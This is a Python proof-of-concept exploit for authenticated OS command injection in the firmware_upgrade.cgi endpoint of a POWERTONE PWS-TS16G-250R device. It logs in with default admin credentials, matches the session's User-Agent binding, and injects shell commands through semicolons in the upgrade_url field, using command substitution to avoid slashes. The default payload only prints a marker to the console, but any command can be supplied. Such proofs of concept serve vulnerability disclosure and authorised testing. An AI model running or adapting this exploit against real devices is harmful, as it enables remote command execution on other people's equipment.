#!/usr/bin/env python3
"""PoC: authenticated OS command injection in POWERTONE PWS-TS16G-250R firmware_upgrade.cgi (CWE-78).

For authorised testing only.

Usage:
    python3 poc_firmware_upgrade_cmdinj.py <device-ip> [port] [--user admin] [--password admin]
                                           [--url 'tftp://1.2.3.4;<command>;/x.bix'] [--ua-class 1|2]
                                           [--no-login]

The API session is bound to the source IP address and the browser class of the User-Agent
(1=Chrome, 2=Firefox, 3=MSIE/Trident, 4=Safari, 5=other), so the script logs in itself and
then sends the upgrade request from the same address with the same User-Agent.

The host part of upgrade_url must not contain '/', so the default payload builds the path
with a command substitution.  It only prints a marker on the device console.
"""
import argparse
import json
import socket

UA = {
    "1": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "2": "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
}
DEFAULT_URL = 'tftp://1.2.3.4;echo CVE-POC-RCE-PROOF > $(echo -e "\\x2fdev\\x2fconsole");/x.bix'


def http(host, port, method, path, body=None, ua=None, timeout=30.0):
    data = body.encode() if body is not None else b""
    req = "%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nConnection: close\r\n" % (method, path, host, ua)
    if body is not None:
        req += ("Content-Type: application/x-www-form-urlencoded; charset=UTF-8\r\n"
                "Content-Length: %d\r\n" % len(data))
    req += "\r\n"
    s = socket.create_connection((host, port), timeout=timeout)
    s.sendall(req.encode() + data)
    chunks = []
    while True:
        try:
            b = s.recv(65536)
        except socket.timeout:
            break
        if not b:
            break
        chunks.append(b)
    s.close()
    return b"".join(chunks).decode("latin1", "replace")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host")
    ap.add_argument("port", type=int, nargs="?", default=80)
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="admin")
    ap.add_argument("--url", default=DEFAULT_URL)
    ap.add_argument("--ua-class", default="1", choices=sorted(UA))
    ap.add_argument("--no-login", action="store_true")
    a = ap.parse_args()
    ua = UA[a.ua_class]
    if not a.no_login:
        body = json.dumps({"login": {"username": a.user, "password": a.password,
                                     "user_ip": "8.8.8.8", "sessid": "8825252"}})
        print("== POST /api/login.cgi\n" + http(a.host, a.port, "POST", "/api/login.cgi", body, ua))
    body = json.dumps({"system": {"firmware": {"upgrade_url": a.url}}})
    print("== POST /api/firmware_upgrade.cgi\n" + http(a.host, a.port, "POST", "/api/firmware_upgrade.cgi", body, ua))


if __name__ == "__main__":
    main()
